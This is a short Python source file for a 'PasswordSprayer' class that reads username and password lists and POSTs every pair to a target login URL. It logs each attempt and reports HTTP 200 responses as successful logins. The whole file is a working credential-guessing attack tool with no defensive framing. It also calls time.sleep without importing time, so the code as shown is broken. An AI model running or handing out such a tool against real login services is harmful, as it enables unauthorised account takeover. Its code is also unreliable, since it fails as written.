import logging
import requests

class PasswordSprayer:
    def __init__(self, target: str, users_file: str, passwords_file: str, delay: float = 0.5):
        self.target = target
        self.users_file = users_file
        self.passwords_file = passwords_file
        self.delay = delay
        self.users = self._load_users()
        self.passwords = self._load_passwords()

    def _load_users(self):
        try:
            with open(self.users_file, 'r') as f:
                return [line.strip() for line in f.readlines() if line.strip()]
        except IOError as e:
            logging.error(f"Failed to read users file: {self.users_file}. {e}")
            return []

    def _load_passwords(self):
        try:
            with open(self.passwords_file, 'r') as f:
                return [line.strip() for line in f.readlines() if line.strip()]
        except IOError as e:
            logging.error(f"Failed to read passwords file: {self.passwords_file}. {e}")
            return []

    def _spray_password(self, username: str, password: str):
        try:
            response = requests.post(self.target, data={'username': username, 'password': password}, timeout=10)
            response.raise_for_status()
            logging.info(f"Attempted {username}:{password} - Status Code: {response.status_code}")
            return response.status_code
        except requests.exceptions.RequestException as e:
            logging.error(f"Request failed for {username}:{password}. {e}")
            return None

    def run(self):
        for username in self.users:
            for password in self.passwords:
                status_code = self._spray_password(username, password)
                if status_code == 200:
                    logging.warning(f"Successful login with {username}:{password}")
                time.sleep(self.delay)